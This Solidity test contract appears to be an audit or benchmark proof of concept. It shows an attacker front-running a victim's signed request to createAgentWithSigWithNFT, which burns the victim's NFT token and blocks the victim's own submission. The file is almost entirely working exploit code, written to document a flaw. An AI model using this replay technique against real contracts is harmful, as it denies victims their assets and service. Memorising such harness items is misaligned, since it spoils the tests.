// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L02_r2 is ExhibitHarness {
    MockERC721 nft;

    function _setup() private {
        nft = new MockERC721();
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        blueprint.setNFTContractAddress(address(nft));
    }

    function _sig(bytes32 pid, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setup();

        bytes32 pid1 = keccak256("nft-agent-1");
        bytes32 pid2 = keccak256("nft-agent-2");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://example.com";

        // probe before: victim legitimately creates an agent with NFT token 2
        bytes memory data2 = abi.encodeCall(
            blueprint.createAgentWithSigWithNFT, (pid2, proposal, address(0), serverURL, _sig(pid2, proposal, serverURL), 2)
        );
        vm.prank(victim);
        (bool okBefore,) = address(blueprint).call(data2);
        assertTrue(okBefore, "probe before failed");

        // attack: attacker replays victim's signature for token 1 from their own address
        vm.startPrank(attacker);
        blueprint.createAgentWithSigWithNFT(
            pid1, proposal, address(0), serverURL, _sig(pid1, proposal, serverURL), 1
        );
        vm.stopPrank();

        // probe after: victim's own fresh submission for token 1 must now revert (tokenId burned)
        bytes memory data1 = abi.encodeCall(
            blueprint.createAgentWithSigWithNFT, (pid1, proposal, address(0), serverURL, _sig(pid1, proposal, serverURL), 1)
        );
        vm.prank(victim);
        (bool okAfter,) = address(blueprint).call(data1);
        assertFalse(okAfter, "victim submission should be blocked");
    }
}

